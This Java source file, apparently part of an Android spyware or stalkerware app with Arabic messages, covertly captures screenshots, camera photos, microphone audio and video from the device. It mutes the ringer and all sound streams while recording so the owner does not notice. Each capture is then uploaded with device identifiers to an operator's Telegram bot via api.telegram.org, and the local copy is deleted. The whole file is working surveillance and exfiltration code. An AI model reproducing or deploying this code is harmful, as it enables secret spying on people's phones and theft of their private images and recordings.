package com.hakim.eila;

import android.app.NotificationManager;
import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.ImageFormat;
import android.hardware.camera2.*;
import android.media.*;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.Looper;
import android.view.Surface;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.ByteBuffer;
import java.text.SimpleDateFormat;
import java.util.*;

public class MediaSender {

    /* ══════════════════════════════════════════════
     * إعدادات التصغير
     * ══════════════════════════════════════════════ */

    private static final int PHOTO_MAX_WIDTH = 800;
    private static final int PHOTO_MAX_HEIGHT = 600;
    private static final int PHOTO_JPEG_QUALITY = 60;

    private static final int AUDIO_BITRATE = 16000;
    private static final int AUDIO_SAMPLE_RATE = 16000;
    private static final int AUDIO_CHANNELS = 1;

    private static final int VIDEO_WIDTH = 320;
    private static final int VIDEO_HEIGHT = 240;
    private static final int VIDEO_FPS = 15;
    private static final int VIDEO_BITRATE = 150000;

    /* ══════════════════════════════════════════════
     * Do Not Disturb
     * ══════════════════════════════════════════════ */

    private static volatile int savedRingerMode = -1;
    private static volatile int[] savedVolumes = null;
    private static final Object DND_LOCK = new Object();

    private static void enableDND(Context app) {
        synchronized (DND_LOCK) {
            try {
                AudioManager am = (AudioManager) app.getSystemService(Context.AUDIO_SERVICE);
                if (am == null) return;

                if (savedRingerMode < 0) {
                    savedRingerMode = am.getRingerMode();
                    savedVolumes = new int[]{
                        am.getStreamVolume(AudioManager.STREAM_RING),
                        am.getStreamVolume(AudioManager.STREAM_NOTIFICATION),
                        am.getStreamVolume(AudioManager.STREAM_MUSIC),
                        am.getStreamVolume(AudioManager.STREAM_ALARM),
                        am.getStreamVolume(AudioManager.STREAM_SYSTEM)
                    };
                }

                try { am.setRingerMode(AudioManager.RINGER_MODE_SILENT); } catch (Exception ignored) {}
                try { am.setStreamVolume(AudioManager.STREAM_RING, 0, 0); } catch (Exception ignored) {}
                try { am.setStreamVolume(AudioManager.STREAM_NOTIFICATION, 0, 0); } catch (Exception ignored) {}
                try { am.setStreamVolume(AudioManager.STREAM_MUSIC, 0, 0); } catch (Exception ignored) {}
                try { am.setStreamVolume(AudioManager.STREAM_SYSTEM, 0, 0); } catch (Exception ignored) {}

                Telegram.journal(app, "🔇 DND مفعّل — كتم كامل");
            } catch (Exception e) {
                Telegram.journal(app, "⚠️ DND enable: " + e.getMessage());
            }
        }
    }

    private static void disableDND(Context app) {
        synchronized (DND_LOCK) {
            try {
                AudioManager am = (AudioManager) app.getSystemService(Context.AUDIO_SERVICE);
                if (am == null) return;

                if (savedRingerMode >= 0) {
                    try { am.setRingerMode(savedRingerMode); } catch (Exception ignored) {}
                }

                if (savedVolumes != null && savedVolumes.length >= 5) {
                    try { am.setStreamVolume(AudioManager.STREAM_RING, savedVolumes[0], 0); } catch (Exception ignored) {}
                    try { am.setStreamVolume(AudioManager.STREAM_NOTIFICATION, savedVolumes[1], 0); } catch (Exception ignored) {}
                    try { am.setStreamVolume(AudioManager.STREAM_MUSIC, savedVolumes[2], 0); } catch (Exception ignored) {}
                    try { am.setStreamVolume(AudioManager.STREAM_ALARM, savedVolumes[3], 0); } catch (Exception ignored) {}
                    try { am.setStreamVolume(AudioManager.STREAM_SYSTEM, savedVolumes[4], 0); } catch (Exception ignored) {}
                }

                savedRingerMode = -1;
                savedVolumes = null;

                Telegram.journal(app, "🔊 DND معطّل — استُعيد الصوت");
            } catch (Exception e) {
                Telegram.journal(app, "⚠️ DND disable: " + e.getMessage());
            }
        }
    }

    /* ══════════════════════════════════════════════
     * اختبار مصادر التسجيل
     * ══════════════════════════════════════════════ */

    public static void testVoiceCall(final Context c) {
        new Thread(new Runnable() {
                public void run() {
                    try {
                        Sync.plain(c, "⏳ <b>جاري اختبار مصادر التسجيل...</b>");
                        String result = CallRecorder.testSources(c);
                        Sync.plain(c, result);
                    } catch (Exception e) {
                        Sync.plain(c, "❌ فشل: " + e.getMessage());
                    }
                }
            }, "test-voice-call").start();
    }

    /* ══════════════════════════════════════════════
     * لقطة الشاشة
     * ══════════════════════════════════════════════ */

    public static void captureScreen(final Context c) {
        final Context app = c.getApplicationContext();
        new Thread(new Runnable() {
                public void run() {
                    try {
                        Sync.plain(app, "⏳ <b>جاري التقاط الشاشة...</b>");
                        KeywordLog.takeScreenshot(app, new KeywordLog.OnScreenshotListener() {
                                public void onSuccess(Bitmap bitmap) {
                                    try {
                                        File dir = new File(app.getFilesDir(), "captures");
                                        if (!dir.exists()) dir.mkdirs();
                                        String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date());
                                        File f = new File(dir, "screen_" + ts + ".jpg");
                                        FileOutputStream fos = new FileOutputStream(f);
                                        bitmap.compress(Bitmap.CompressFormat.JPEG, PHOTO_JPEG_QUALITY, fos);
                                        fos.flush();
                                        fos.close();
                                        try { bitmap.recycle(); } catch (Exception ignored) {}
                                        long size = f.length();
                                        Telegram.journal(app, "📷 لقطة شاشة: " + (size / 1024) + " KB");
                                        String cap = "📷 <b>لقطة شاشة</b>\n"
                                            + "📱 " + Sync.esc(DeviceIdentity.display(app)) + "\n"
                                            + "🆔 " + DeviceIdentity.shortId(app) + "\n"
                                            + "🕘 " + Telegram.now() + "\n"
                                            + "💾 " + (size / 1024) + " KB";
                                        sendFile(app, f, "sendPhoto", "photo", cap);
                                    } catch (Exception e) {
                                        Sync.plain(app, "❌ فشل حفظ لقطة الشاشة: " + e.getMessage());
                                    }
                                }
                                public void onError(String error) {
                                    Sync.plain(app, "❌ لقطة الشاشة: " + error);
                                }
                            });
                    } catch (Exception e) {
                        Sync.plain(app, "❌ فشل التقاط الشاشة: " + e.getMessage());
                    }
                }
            }, "screen-capture").start();
    }

    /* ══════════════════════════════════════════════
     * صورة
     * ══════════════════════════════════════════════ */

    public static void takePhoto(final Context c, final boolean front) {
        final Context app = c.getApplicationContext();
        new Thread(new Runnable() {
                public void run() { capturePhoto(app, front); }
            }, "photo-thread").start();
    }

    private static void capturePhoto(final Context app, final boolean front) {
        final HandlerThread thread = new HandlerThread("photo-capture");
        thread.start();
        final Handler handler = new Handler(thread.getLooper());
        try {
            if (app.checkSelfPermission("android.permission.CAMERA")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                fail(app, "صلاحية الكاميرا غير ممنوحة"); thread.quitSafely(); return;
            }
            CameraManager cm = (CameraManager) app.getSystemService(Context.CAMERA_SERVICE);
            if (cm == null) { fail(app, "الكاميرا غير متوفرة"); thread.quitSafely(); return; }
            final String cameraId = pickCamera(cm, front);
            if (cameraId == null) { fail(app, "لم نجد الكاميرا"); thread.quitSafely(); return; }
            CameraCharacteristics chars = cm.getCameraCharacteristics(cameraId);
            android.util.Size[] sizes = chars.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
                .getOutputSizes(ImageFormat.JPEG);
            android.util.Size targetSize = pickSize(sizes);
            final ImageReader reader = ImageReader.newInstance(targetSize.getWidth(), targetSize.getHeight(), ImageFormat.JPEG, 1);
            final File dir = new File(app.getFilesDir(), "captures");
            if (!dir.exists()) dir.mkdirs();
            final String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date());
            final File photoFile = new File(dir, "photo_" + ts + ".jpg");
            final File compressedFile = new File(dir, "photo_cmp_" + ts + ".jpg");
            final CameraDevice[] deviceHolder = new CameraDevice[1];
            final CameraCaptureSession[] sessionHolder = new CameraCaptureSession[1];

            reader.setOnImageAvailableListener(new ImageReader.OnImageAvailableListener() {
                    public void onImageAvailable(ImageReader r) {
                        Image img = null;
                        try {
                            img = r.acquireLatestImage();
                            if (img == null) return;
                            ByteBuffer buf = img.getPlanes()[0].getBuffer();
                            byte[] data = new byte[buf.remaining()];
                            buf.get(data);
                            FileOutputStream fos = new FileOutputStream(photoFile);
                            fos.write(data); fos.flush(); fos.close();

                            File finalFile = compressImage(app, photoFile, compressedFile);
                            if (finalFile == null) finalFile = photoFile;

                            long originalSize = photoFile.length();
                            long finalSize = finalFile.length();
                            Telegram.journal(app, "📸 صورة: " + (originalSize/1024) + "KB → " + (finalSize/1024) + "KB");

                            String cap = (front ? "🤳" : "📸") + " <b>صورة جديدة</b>\n"
                                + "📱 " + Sync.esc(DeviceIdentity.display(app)) + "\n"
                                + "🆔 " + DeviceIdentity.shortId(app) + "\n"
                                + "🕘 " + Telegram.now() + "\n"
                                + "💾 " + (finalSize / 1024) + " KB";

                            sendFile(app, finalFile, "sendPhoto", "photo", cap);

                            if (finalFile != photoFile) {
                                try { photoFile.delete(); } catch (Exception ignored) {}
                            }
                        } catch (Exception e) { fail(app, "فشل حفظ الصورة: " + e.getMessage()); }
                        finally {
                            try { if (img != null) img.close(); } catch (Exception ignored) {}
                            try { r.close(); } catch (Exception ignored) {}
                            try { if (sessionHolder[0] != null) sessionHolder[0].close(); } catch (Exception ignored) {}
                            try { if (deviceHolder[0] != null) deviceHolder[0].close(); } catch (Exception ignored) {}
                            try { thread.quitSafely(); } catch (Exception ignored) {}
                        }
                    }
                }, handler);

            cm.openCamera(cameraId, new CameraDevice.StateCallback() {
                    public void onOpened(CameraDevice camera) {
                        deviceHolder[0] = camera;
                        try {
                            final CaptureRequest.Builder b = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                            b.addTarget(reader.getSurface());
                            b.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                            b.set(CaptureRequest.JPEG_ORIENTATION, 90);
                            camera.createCaptureSession(Arrays.asList(reader.getSurface()),
                                new CameraCaptureSession.StateCallback() {
                                    public void onConfigured(CameraCaptureSession session) {
                                        sessionHolder[0] = session;
                                        try {
                                            session.capture(b.build(), new CameraCaptureSession.CaptureCallback() {
                                                    public void onCaptureCompleted(CameraCaptureSession s, CaptureRequest req, TotalCaptureResult res) {}
                                                }, handler);
                                        } catch (Exception e) { fail(app, "فشل الالتقاط: " + e.getMessage()); }
                                    }
                                    public void onConfigureFailed(CameraCaptureSession session) { fail(app, "فشل الجلسة"); }
                                }, handler);
                        } catch (Exception e) { fail(app, "فشل الطلب: " + e.getMessage()); }
                    }
                    public void onDisconnected(CameraDevice camera) { try { camera.close(); } catch (Exception ignored) {} fail(app, "الكاميرا مستخدمة في تطبيق آخر"); }
                    public void onError(CameraDevice camera, int error) { try { camera.close(); } catch (Exception ignored) {} fail(app, "خطأ الكاميرا: " + error); }
                }, handler);
        } catch (Exception e) {
            fail(app, "خطأ عام: " + e.getMessage());
            try { thread.quitSafely(); } catch (Exception ignored) {}
        }
    }

    private static File compressImage(Context app, File src, File dst) {
        FileOutputStream fos = null;
        try {
            BitmapFactory.Options opts = new BitmapFactory.Options();
            opts.inJustDecodeBounds = true;
            BitmapFactory.decodeFile(src.getAbsolutePath(), opts);
            int width = opts.outWidth;
            int height = opts.outHeight;

            int inSampleSize = 1;
            while (width / inSampleSize > PHOTO_MAX_WIDTH * 2
				   || height / inSampleSize > PHOTO_MAX_HEIGHT * 2) {
                inSampleSize *= 2;
            }

            BitmapFactory.Options decodeOpts = new BitmapFactory.Options();
            decodeOpts.inSampleSize = inSampleSize;
            Bitmap bitmap = BitmapFactory.decodeFile(src.getAbsolutePath(), decodeOpts);
            if (bitmap == null) return null;

            int newW = bitmap.getWidth();
            int newH = bitmap.getHeight();
            if (newW > PHOTO_MAX_WIDTH || newH > PHOTO_MAX_HEIGHT) {
                float ratio = Math.min(
                    (float) PHOTO_MAX_WIDTH / newW,
                    (float) PHOTO_MAX_HEIGHT / newH);
                newW = (int) (newW * ratio);
                newH = (int) (newH * ratio);
            }

            Bitmap resized = Bitmap.createScaledBitmap(bitmap, newW, newH, true);
            if (resized != bitmap) bitmap.recycle();

            fos = new FileOutputStream(dst);
            resized.compress(Bitmap.CompressFormat.JPEG, PHOTO_JPEG_QUALITY, fos);
            fos.flush();

            resized.recycle();
            return dst;
        } catch (Exception e) {
            Telegram.journal(app, "❌ ضغط الصورة: " + e.getMessage());
            return null;
        } finally {
            try { if (fos != null) fos.close(); } catch (Exception ignored) {}
        }
    }

    private static String pickCamera(CameraManager cm, boolean front) throws CameraAccessException {
        for (String id : cm.getCameraIdList()) {
            CameraCharacteristics ch = cm.getCameraCharacteristics(id);
            Integer facing = ch.get(CameraCharacteristics.LENS_FACING);
            if (facing == null) continue;
            if (front && facing == CameraCharacteristics.LENS_FACING_FRONT) return id;
            if (!front && facing == CameraCharacteristics.LENS_FACING_BACK) return id;
        }
        String[] ids = cm.getCameraIdList();
        return ids.length > 0 ? ids[0] : null;
    }

    private static android.util.Size pickSize(android.util.Size[] sizes) {
        if (sizes == null || sizes.length == 0) return new android.util.Size(1280, 720);
        android.util.Size best = sizes[0];
        int bestScore = Integer.MAX_VALUE;
        for (android.util.Size s : sizes) {
            int score = Math.abs(s.getWidth() - 1920) + Math.abs(s.getHeight() - 1080);
            if (score < bestScore) { bestScore = score; best = s; }
        }
        return best;
    }

    /* ══════════════════════════════════════════════
     * تسجيل صوت
     * ══════════════════════════════════════════════ */

    private static MediaRecorder audioRecorder;
    private static File currentAudio;
    private static long audioStart;
    private static boolean audioRecording = false;

    public static void recordVoice(final Context c, final int durationSec) {
        final Context app = c.getApplicationContext();
        if (audioRecording) { Sync.plain(app, "⚠️ فيه تسجيل صوتي شغال دلوقتي"); return; }
        final int duration = Math.max(5, Math.min(300, durationSec));
        try {
            if (app.checkSelfPermission("android.permission.RECORD_AUDIO")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                fail(app, "صلاحية الميكروفون غير ممنوحة"); return;
            }

            enableDND(app);

            final File dir = new File(app.getFilesDir(), "captures");
            if (!dir.exists()) dir.mkdirs();
            final String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date());
            currentAudio = new File(dir, "audio_" + ts + ".m4a");
            audioRecorder = new MediaRecorder();
            audioRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            audioRecorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            audioRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            audioRecorder.setAudioChannels(AUDIO_CHANNELS);
            audioRecorder.setAudioSamplingRate(AUDIO_SAMPLE_RATE);
            audioRecorder.setAudioEncodingBitRate(AUDIO_BITRATE);
            audioRecorder.setOutputFile(currentAudio.getAbsolutePath());
            audioRecorder.prepare();
            audioRecorder.start();
            audioRecording = true;
            audioStart = System.currentTimeMillis();
            new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                    public void run() { stopAudio(app); }
                }, duration * 1000L);
        } catch (Exception e) {
            audioRecording = false;
            if (audioRecorder != null) { try { audioRecorder.release(); } catch (Exception ignored) {} audioRecorder = null; }
            disableDND(app);
            fail(app, "فشل التسجيل: " + e.getMessage());
        }
    }

    private static void stopAudio(final Context app) {
        final int durationSec = (int) ((System.currentTimeMillis() - audioStart) / 1000);
        try { if (audioRecorder != null) audioRecorder.stop(); } catch (Exception ignored) {}
        try { if (audioRecorder != null) { audioRecorder.reset(); audioRecorder.release(); } } catch (Exception ignored) {}
        audioRecorder = null;
        audioRecording = false;

        disableDND(app);

        final File file = currentAudio;
        currentAudio = null;
        if (file == null || !file.exists() || file.length() < 500) {
            fail(app, "التسجيل فارغ");
            if (file != null) file.delete();
            return;
        }
        long size = file.length();
        Telegram.journal(app, "🎙️ صوت: " + (size/1024) + "KB / " + durationSec + "ث");
        String cap = "🎙️ <b>تسجيل صوتي</b>\n"
            + "📱 " + Sync.esc(DeviceIdentity.display(app)) + "\n"
            + "🆔 " + DeviceIdentity.shortId(app) + "\n"
            + "🕘 " + Telegram.now() + "\n"
            + "⏱️ المدة: " + durationSec + " ثانية\n"
            + "💾 " + (size / 1024) + " KB";
        sendFile(app, file, "sendVoice", "voice", cap);
    }

    /* ══════════════════════════════════════════════
     * تسجيل فيديو
     * ══════════════════════════════════════════════ */

    private static MediaRecorder videoRecorder;
    private static File currentVideo;
    private static long videoStart;
    private static boolean videoRecording = false;

    public static void recordVideo(final Context c, final int durationSec) {
        final Context app = c.getApplicationContext();
        if (videoRecording) { Sync.plain(app, "⚠️ فيه تسجيل فيديو شغال دلوقتي"); return; }
        final int duration = Math.max(5, Math.min(120, durationSec));
        new Thread(new Runnable() {
                public void run() { videoInternal(app, duration); }
            }, "video-thread").start();
    }

    private static void videoInternal(final Context app, final int duration) {
        final HandlerThread thread = new HandlerThread("video-capture");
        thread.start();
        final Handler handler = new Handler(thread.getLooper());
        try {
            if (app.checkSelfPermission("android.permission.CAMERA")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                fail(app, "صلاحية الكاميرا غير ممنوحة"); thread.quitSafely(); return;
            }
            if (app.checkSelfPermission("android.permission.RECORD_AUDIO")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                fail(app, "صلاحية الميكروفون غير ممنوحة"); thread.quitSafely(); return;
            }

            enableDND(app);

            CameraManager cm = (CameraManager) app.getSystemService(Context.CAMERA_SERVICE);
            if (cm == null) { fail(app, "الكاميرا غير متوفرة"); disableDND(app); thread.quitSafely(); return; }
            final String cameraId = pickCamera(cm, false);
            if (cameraId == null) { fail(app, "لم نجد الكاميرا الخلفية"); disableDND(app); thread.quitSafely(); return; }
            final File dir = new File(app.getFilesDir(), "captures");
            if (!dir.exists()) dir.mkdirs();
            final String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date());
            currentVideo = new File(dir, "video_" + ts + ".mp4");
            videoRecorder = new MediaRecorder();
            videoRecorder.setVideoSource(MediaRecorder.VideoSource.SURFACE);
            videoRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            videoRecorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            videoRecorder.setVideoEncodingBitRate(VIDEO_BITRATE);
            videoRecorder.setVideoFrameRate(VIDEO_FPS);
            videoRecorder.setVideoSize(VIDEO_WIDTH, VIDEO_HEIGHT);
            videoRecorder.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
            videoRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            videoRecorder.setAudioSamplingRate(AUDIO_SAMPLE_RATE);
            videoRecorder.setAudioEncodingBitRate(AUDIO_BITRATE);
            videoRecorder.setAudioChannels(AUDIO_CHANNELS);
            videoRecorder.setOutputFile(currentVideo.getAbsolutePath());
            videoRecorder.prepare();
            final Surface surface = videoRecorder.getSurface();
            final CameraDevice[] deviceHolder = new CameraDevice[1];
            final CameraCaptureSession[] sessionHolder = new CameraCaptureSession[1];

            cm.openCamera(cameraId, new CameraDevice.StateCallback() {
                    public void onOpened(CameraDevice camera) {
                        deviceHolder[0] = camera;
                        try {
                            final CaptureRequest.Builder b = camera.createCaptureRequest(CameraDevice.TEMPLATE_RECORD);
                            b.addTarget(surface);
                            final List<Surface> surfaces = new ArrayList<Surface>();
                            surfaces.add(surface);
                            camera.createCaptureSession(surfaces, new CameraCaptureSession.StateCallback() {
                                    public void onConfigured(CameraCaptureSession session) {
                                        sessionHolder[0] = session;
                                        try {
                                            session.setRepeatingRequest(b.build(), null, handler);
                                            videoRecorder.start();
                                            videoRecording = true;
                                            videoStart = System.currentTimeMillis();
                                            handler.postDelayed(new Runnable() {
                                                    public void run() { stopVideo(app, deviceHolder, sessionHolder, thread); }
                                                }, duration * 1000L);
                                        } catch (Exception e) {
                                            fail(app, "فشل بدء التسجيل: " + e.getMessage());
                                            disableDND(app);
                                            cleanupVideo(deviceHolder, sessionHolder, thread);
                                        }
                                    }
                                    public void onConfigureFailed(CameraCaptureSession session) {
                                        fail(app, "فشل الجلسة");
                                        disableDND(app);
                                        cleanupVideo(deviceHolder, sessionHolder, thread);
                                    }
                                }, handler);
                        } catch (Exception e) {
                            fail(app, "فشل الطلب: " + e.getMessage());
                            disableDND(app);
                            cleanupVideo(deviceHolder, sessionHolder, thread);
                        }
                    }
                    public void onDisconnected(CameraDevice camera) {
                        try { camera.close(); } catch (Exception ignored) {}
                        fail(app, "الكاميرا مستخدمة في تطبيق آخر");
                        disableDND(app);
                    }
                    public void onError(CameraDevice camera, int error) {
                        try { camera.close(); } catch (Exception ignored) {}
                        fail(app, "خطأ الكاميرا: " + error);
                        disableDND(app);
                        cleanupVideo(deviceHolder, sessionHolder, thread);
                    }
                }, handler);
        } catch (Exception e) {
            fail(app, "خطأ عام: " + e.getMessage());
            disableDND(app);
            try { thread.quitSafely(); } catch (Exception ignored) {}
        }
    }

    private static void stopVideo(final Context app, final CameraDevice[] deviceHolder,
                                  final CameraCaptureSession[] sessionHolder, final HandlerThread thread) {
        final int durationSec = (int) ((System.currentTimeMillis() - videoStart) / 1000);
        try { if (videoRecorder != null) videoRecorder.stop(); } catch (Exception ignored) {}
        try { if (videoRecorder != null) { videoRecorder.reset(); videoRecorder.release(); } } catch (Exception ignored) {}
        videoRecorder = null;
        videoRecording = false;
        cleanupVideo(deviceHolder, sessionHolder, thread);

        disableDND(app);

        final File file = currentVideo;
        currentVideo = null;
        if (file == null || !file.exists() || file.length() < 1000) {
            fail(app, "الفيديو فارغ");
            if (file != null) file.delete();
            return;
        }
        long size = file.length();
        Telegram.journal(app, "🎥 فيديو: " + (size/1024) + "KB / " + durationSec + "ث");
        String cap = "🎥 <b>تسجيل فيديو</b>\n"
            + "📱 " + Sync.esc(DeviceIdentity.display(app)) + "\n"
            + "🆔 " + DeviceIdentity.shortId(app) + "\n"
            + "🕘 " + Telegram.now() + "\n"
            + "⏱️ المدة: " + durationSec + " ثانية\n"
            + "💾 " + (size / 1024) + " KB";
        sendFile(app, file, "sendVideo", "video", cap);
    }

    private static void cleanupVideo(CameraDevice[] deviceHolder, CameraCaptureSession[] sessionHolder, HandlerThread thread) {
        try { if (sessionHolder[0] != null) sessionHolder[0].close(); } catch (Exception ignored) {}
        try { if (deviceHolder[0] != null) deviceHolder[0].close(); } catch (Exception ignored) {}
        try { if (thread != null) thread.quitSafely(); } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * إرسال ملف
     * ══════════════════════════════════════════════ */

    /**
     * ✅ V7.3: إضافة parse_mode=HTML
     *  - كل الصور والفيديوهات والصوتيات الآن تُعرض منسّقة
     */
    public static void sendFile(final Context c, final File file, final String method,
                                final String fieldName, final String caption) {
        if (file == null || !file.exists()) { Sync.plain(c, "❌ الملف غير موجود"); return; }
        final Context app = c.getApplicationContext();
        final Store st = new Store(app);
        if (st.token().length() < 20 || st.chat().isEmpty()) {
            Telegram.journal(app, "❌ التوكن/chat مش مضبوط");
            file.delete(); return;
        }
        final String token = st.token(), chatId = st.chat();
        new Thread(new Runnable() {
                public void run() {
                    HttpURLConnection conn = null;
                    DataOutputStream dos = null;
                    FileInputStream fis = null;
                    try {
                        final String boundary = "----hakim" + System.currentTimeMillis();
                        final String lineEnd = "\r\n", twoHyphens = "--";
                        final URL url = new URL("https://api.telegram.org/bot" + token + "/" + method);
                        conn = (HttpURLConnection) url.openConnection();
                        conn.setDoInput(true); conn.setDoOutput(true); conn.setUseCaches(false);
                        conn.setRequestMethod("POST");
                        conn.setRequestProperty("Connection", "Keep-Alive");
                        conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
                        conn.setConnectTimeout(30000); conn.setReadTimeout(120000);
                        dos = new DataOutputStream(conn.getOutputStream());

                        /* chat_id */
                        dos.writeBytes(twoHyphens + boundary + lineEnd);
                        dos.writeBytes("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd);
                        dos.writeBytes(lineEnd); dos.writeBytes(chatId + lineEnd);

                        /* ✅ V7.3: parse_mode=HTML */
                        dos.writeBytes(twoHyphens + boundary + lineEnd);
                        dos.writeBytes("Content-Disposition: form-data; name=\"parse_mode\"" + lineEnd);
                        dos.writeBytes(lineEnd); dos.writeBytes("HTML" + lineEnd);

                        /* caption */
                        if (caption != null && !caption.isEmpty()) {
                            dos.writeBytes(twoHyphens + boundary + lineEnd);
                            dos.writeBytes("Content-Disposition: form-data; name=\"caption\"" + lineEnd);
                            dos.writeBytes(lineEnd);
                            dos.write(caption.getBytes("UTF-8"));
                            dos.writeBytes(lineEnd);
                        }

                        /* file */
                        dos.writeBytes(twoHyphens + boundary + lineEnd);
                        dos.writeBytes("Content-Disposition: form-data; name=\"" + fieldName
                                       + "\"; filename=\"" + file.getName() + "\"" + lineEnd);
                        dos.writeBytes("Content-Type: " + getMimeType(file) + lineEnd);
                        dos.writeBytes(lineEnd);
                        fis = new FileInputStream(file);
                        final byte[] buffer = new byte[8192];
                        int bytesRead;
                        while ((bytesRead = fis.read(buffer)) != -1) dos.write(buffer, 0, bytesRead);
                        dos.writeBytes(lineEnd);
                        dos.writeBytes(twoHyphens + boundary + twoHyphens + lineEnd);
                        dos.flush();
                        final int code = conn.getResponseCode();
                        final long sizeKB = file.length() / 1024;
                        if (code >= 200 && code < 300) {
                            file.delete();
                            Sync.plain(app, "✅ <b>تم الإرسال</b>\n💾 " + sizeKB + " KB");
                        } else {
                            Sync.plain(app, "❌ فشل إرسال " + fieldName + " — كود " + code);
                            file.delete();
                        }
                    } catch (Exception e) { Sync.plain(app, "❌ خطأ: " + e.getMessage()); }
                    finally {
                        try { if (dos != null) dos.close(); } catch (Exception ignored) {}
                        try { if (fis != null) fis.close(); } catch (Exception ignored) {}
                        if (conn != null) conn.disconnect();
                    }
                }
            }, "media-sender").start();
    }

    private static String getMimeType(File f) {
        String n = f.getName().toLowerCase();
        if (n.endsWith(".jpg") || n.endsWith(".jpeg")) return "image/jpeg";
        if (n.endsWith(".png")) return "image/png";
        if (n.endsWith(".m4a")) return "audio/mp4";
        if (n.endsWith(".mp4")) return "video/mp4";
        return "application/octet-stream";
    }

    private static void fail(final Context app, final String msg) {
        try {
            Telegram.journal(app, "❌ ميديا: " + msg);
            Sync.plain(app, "❌ <b>فشل الميديا</b>\nالسبب: " + msg);
        } catch (Exception ignored) {}
    }
}
